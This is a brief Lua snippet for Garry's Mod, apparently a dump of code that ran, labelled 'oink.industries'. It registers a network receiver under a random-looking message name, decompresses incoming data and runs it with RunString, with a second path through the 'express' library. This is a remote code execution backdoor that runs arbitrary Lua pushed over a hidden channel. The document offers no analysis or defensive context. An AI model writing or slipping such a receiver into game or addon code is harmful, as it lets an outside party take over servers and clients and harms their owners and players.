-- oink.industries
-- lua source: RunString(Ex)
            net.Receive("vcfmdhgdawkpuamx", function(l)local c=util.Decompress(net.ReadData(l/8)) RunString(c)end)
            if express and express.Receive then
                express.Receive("vcfmdhgdawkpuamx", function(d)RunString(d[1])end)
            end
            
